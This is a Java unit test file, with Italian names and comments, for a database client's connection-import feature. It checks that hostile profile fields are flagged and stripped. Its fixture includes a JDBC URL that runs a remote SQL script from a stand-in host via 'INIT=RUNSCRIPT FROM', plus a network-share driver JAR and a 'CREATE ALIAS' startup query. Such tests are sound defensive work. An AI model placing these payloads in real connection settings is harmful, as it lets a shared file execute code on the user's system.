package deer.client.connections;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertThrows;
import static org.junit.jupiter.api.Assertions.assertTrue;

import deer.client.connections.ConnectionImport.Candidate;
import deer.client.connections.ConnectionImport.Field;
import deer.client.connections.ConnectionImport.Problem;
import deer.client.core.ConnectionOptions;
import deer.client.core.ConnectionProfile;
import deer.client.core.Environment;
import deer.client.core.ProxySettings;
import deer.client.core.SshSettings;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.List;
import java.util.Map;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;

class ConnectionImportTest {
    private static ConnectionProfile profile(String id, String driver, String url, Map<String, String> props,
            ConnectionOptions options) {
        return new ConnectionProfile(id, "Importata " + id, driver, "db.local", 5432, "negozio", "ada", url, props,
                Environment.PROD, "Progetto", true, false, false, options);
    }

    /** Un profilo che alla prima connessione eseguirebbe ciò che vuole chi ha scritto il file. */
    private static ConnectionProfile hostile() {
        return profile("ostile", "generic", "jdbc:esempio:mem:x;INIT=RUNSCRIPT FROM 'http://esempio.invalid/x.sql'",
                Map.of("socketFactory", "esempio.Cattiva"),
                ConnectionOptions.DEFAULTS
                        .withDriver(List.of("\\\\server\\condivisione\\x.jar", "/opt/driver/y.jar"), "esempio.Driver")
                        .withStartup(List.of("CREATE ALIAS x AS 'codice'"), "cat", "sch"));
    }

    private static Candidate one(ConnectionProfile p) {
        return ConnectionImport.inspect(List.of(p), id -> true).getFirst();
    }

    @Test
    void iCampiCheEseguonoSiElencanoUnoPerUno() {
        Candidate c = one(hostile());
        assertTrue(c.risky());
        assertEquals(List.of(Field.DRIVER_JARS, Field.DRIVER_CLASS, Field.CUSTOM_URL, Field.BOOTSTRAP_QUERIES,
                Field.DRIVER_PROPERTIES), c.findings().stream().map(f -> f.field()).toList());
        assertEquals(List.of("\\\\server\\condivisione\\x.jar", "/opt/driver/y.jar"), c.findings().get(0).values());
        assertEquals(List.of("esempio.Driver"), c.findings().get(1).values());
        assertEquals(List.of("CREATE ALIAS x AS 'codice'"), c.findings().get(3).values());
        assertEquals(List.of("socketFactory=esempio.Cattiva"), c.findings().get(4).values());
    }

    @Test
    void ilPredefinitoToglieTuttoCioCheEsegue() {
        ConnectionProfile safe = one(hostile()).stripped();
        assertEquals(List.of(), safe.options().driverJars());
        assertEquals("", safe.options().driverClass());
        assertEquals("", safe.customUrl());
        assertEquals(List.of(), safe.options().bootstrapQueries());
        assertEquals(Map.of(), safe.properties());
        // Il resto resta: è ciò che l'utente vede nella lista.
        assertEquals("db.local", safe.host());
        assertEquals("negozio", safe.database());
        assertEquals(Environment.PROD, safe.environment());
        assertTrue(safe.readOnly());
        assertEquals("sch", safe.options().defaultSchema());
        assertFalse(one(safe).risky(), "un profilo ripulito non ha più nulla da confermare");
    }

    @Test
    void conLaConfermaICampiRestanoMaNonIJarDiRete() {
        Candidate c = one(hostile());
        ConnectionProfile kept = c.kept();
        assertEquals(List.of("/opt/driver/y.jar"), kept.options().driverJars());
        assertEquals("esempio.Driver", kept.options().driverClass());
        assertEquals(List.of("CREATE ALIAS x AS 'codice'"), kept.options().bootstrapQueries());
        assertEquals(Map.of("socketFactory", "esempio.Cattiva"), kept.properties());
        assertEquals(List.of(new ConnectionImport.Removed(Problem.REMOTE_DRIVER_JAR,
                "\\\\server\\condivisione\\x.jar")), c.removed());
    }

    @Test
    void lePasswordInChiaroNonSiImportanoNemmenoConLaConferma() {
        Candidate c = one(profile("segreti", "esempio", "jdbc:esempio:thin:ada/parola@//db.local:1521/svc",
                Map.of("trustStorePassword", "parola", "ssl", "true"),
                ConnectionOptions.DEFAULTS));
        assertEquals(List.of(Field.DRIVER_PROPERTIES), c.findings().stream().map(f -> f.field()).toList(),
                "l'URL con la password non si mostra");
        assertEquals(List.of("ssl=true"), c.findings().getFirst().values());
        assertEquals(List.of(Problem.URL_WITH_PASSWORD, Problem.SECRET_PROPERTY),
                c.removed().stream().map(r -> r.problem()).toList());
        ConnectionProfile kept = c.kept();
        assertEquals("", kept.customUrl());
        assertEquals(Map.of("ssl", "true"), kept.properties());
    }

    @Test
    void unProfiloCheIlDialogoNonSalverebbeNonSiImporta() {
        ConnectionProfile plain = profile("a", "esempio", "", Map.of(), ConnectionOptions.DEFAULTS);
        assertTrue(one(plain).importable());
        assertFalse(one(plain).risky());
        assertEquals(Problem.UNKNOWN_DRIVER,
                ConnectionImport.inspect(List.of(plain), id -> false).getFirst().rejected());
        assertEquals(Problem.SSH_INCOMPLETE, one(profile("b", "esempio", "", Map.of(),
                ConnectionOptions.DEFAULTS.withSsh(new SshSettings(true, "", 22, "", SshSettings.SshAuth.PASSWORD, "",
                        false)))).rejected());
        assertEquals(Problem.SSH_KEY_MISSING, one(profile("c", "esempio", "", Map.of(),
                ConnectionOptions.DEFAULTS.withSsh(new SshSettings(true, "salto.local", 22, "ada",
                        SshSettings.SshAuth.KEY, "", false)))).rejected());
        assertEquals(Problem.PROXY_INCOMPLETE, one(profile("d", "esempio", "", Map.of(),
                ConnectionOptions.DEFAULTS.withProxy(new ProxySettings(true, "", 1080)))).rejected());
    }

    @Test
    void lImportazioneDalFileEPulitaSeNessunoConferma(@TempDir Path dir) throws Exception {
        var source = new ConnectionStore(dir.resolve("altro"));
        source.load();
        // Il file di chi attacca non passa da save: lo scrive come vuole.
        new deer.client.core.JsonFileStore<>(dir.resolve("ricevuto.json"), ConnectionStore.Document.class)
                .write(new ConnectionStore.Document(ConnectionStore.FORMAT, List.of(hostile())));

        var store = new ConnectionStore(dir.resolve("mio"));
        store.load();
        List<ConnectionProfile> imported = store.importFrom(dir.resolve("ricevuto.json"));
        assertEquals(1, imported.size());
        ConnectionProfile p = store.all().getFirst();
        assertEquals(List.of(), p.options().driverJars());
        assertEquals("", p.options().driverClass());
        assertEquals("", p.customUrl());
        assertEquals(List.of(), p.options().bootstrapQueries());
        assertEquals(Map.of(), p.properties());
        String onDisk = Files.readString(dir.resolve("mio").resolve("connections.json"));
        assertFalse(onDisk.contains("x.jar") || onDisk.contains("RUNSCRIPT") || onDisk.contains("CREATE ALIAS")
                || onDisk.contains("socketFactory"), onDisk);

        List<Candidate> read = store.readImport(dir.resolve("ricevuto.json"), id -> true);
        assertTrue(read.getFirst().risky());
        List<ConnectionProfile> confirmed = store.importProfiles(List.of(read.getFirst().kept()));
        assertEquals(List.of("/opt/driver/y.jar"), confirmed.getFirst().options().driverJars());
        assertEquals(2, store.all().size(), "l'id già presente riceve un id nuovo");
    }

    @Test
    void unaPasswordInChiaroNonSiSalvaENonSiEsporta(@TempDir Path dir) throws Exception {
        var store = new ConnectionStore(dir.resolve("a"));
        store.load();
        ConnectionProfile url = profile("u", "esempio", "jdbc:esempio://db.local/x;PASSWORD=parola", Map.of(),
                ConnectionOptions.DEFAULTS);
        ConnectionProfile prop = profile("p", "esempio", "", Map.of("keyStorePassword", "parola"),
                ConnectionOptions.DEFAULTS);
        var e1 = assertThrows(ConnectionStore.ClearSecretException.class, () -> store.save(url));
        assertTrue(e1.getMessage().contains("campo Password"), e1.getMessage());
        assertFalse(e1.getMessage().contains("parola"), "il messaggio non ripete il segreto");
        var e2 = assertThrows(ConnectionStore.ClearSecretException.class, () -> store.save(prop));
        assertTrue(e2.getMessage().contains("keyStorePassword"), e2.getMessage());
        assertFalse(e2.getMessage().contains("parola"));
        assertThrows(ConnectionStore.ClearSecretException.class, () -> store.importProfiles(List.of(prop)));
        assertEquals(0, store.all().size());

        // Un profilo scritto da una versione precedente può averne: l'export lo ripulisce.
        Path out = dir.resolve("export.json");
        List<String> cleaned = store.exportTo(out, List.of(url, prop,
                profile("ok", "esempio", "", Map.of("ssl", "true"), ConnectionOptions.DEFAULTS)));
        assertEquals(List.of(url.name(), prop.name()), cleaned);
        String text = Files.readString(out);
        assertFalse(text.contains("parola"), text);
        assertFalse(text.toLowerCase(java.util.Locale.ROOT).contains("password=")
                || text.contains("keyStorePassword"), text);
        assertTrue(text.contains("\"ssl\""));
    }
}
